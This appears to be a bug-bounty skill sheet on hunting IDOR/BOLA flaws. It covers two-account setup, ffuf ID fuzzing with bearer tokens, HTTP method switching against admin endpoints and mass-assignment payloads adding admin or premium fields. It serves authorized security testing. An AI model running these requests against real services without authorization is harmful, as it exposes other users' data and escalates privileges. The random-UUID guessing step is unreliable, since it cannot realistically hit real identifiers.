# Skill: IDOR / BOLA

## Two-Account Setup (Required)
Always hunt IDOR with two accounts:
- Account A: attacker (your main test account)
- Account B: victim (second test account)

Proof = Account A's token accessing Account B's resources.

## Detection Pattern
```bash
# Intercept any request with an ID parameter
# Change ID to your victim account's ID
# If response contains victim's data = IDOR confirmed

# Common ID locations:
# URL path: /api/orders/12345
# Query param: ?invoice_id=12345
# Request body: {"user_id": "12345"}
# Headers: X-User-ID: 12345
```

## UUID IDOR
```bash
# UUIDs look random but often come from predictable seeds
# Collect UUIDs from your account's API responses
# Try them in other users' endpoints
# Or: find endpoints that accept sequential IDs even when UUIDs expected

# Mass UUID generation attempt
python3 -c "import uuid; [print(uuid.uuid4()) for _ in range(1000)]" > uuids.txt
ffuf -w uuids.txt -u https://target.com/api/profile/FUZZ -H "Authorization: Bearer VICTIM_TOKEN"
```

## HTTP Method Switching
```bash
# If GET is restricted, try other methods
GET  /api/admin/users/123  → 403
POST /api/admin/users/123  → 200?
PUT  /api/admin/users/123  → 200?
HEAD /api/admin/users/123  → reveals info in headers?
```

## Mass Assignment IDOR
```bash
# Try adding admin/privileged fields in update requests
PATCH /api/users/me
{"username": "attacker", "role": "admin", "admin": true}

# Or escalate via account update
PUT /api/account/update
{"email": "me@test.com", "is_premium": true, "account_type": "enterprise"}
```

## ffuf Automation
```bash
# Sequential ID testing
ffuf -w /path/to/ids.txt \
  -u "https://target.com/api/invoices/FUZZ" \
  -H "Authorization: Bearer ATTACKER_TOKEN" \
  -mc 200 -fs 0

# Generate sequential IDs
seq 1 10000 > ids.txt
```

## Impact Escalation
- Horizontal IDOR (same privilege, different user) = High
- Vertical IDOR (access admin resources as normal user) = Critical
- Mass IDOR (extract all users' data) = Critical
- Financial IDOR (view/modify other users' payments) = Critical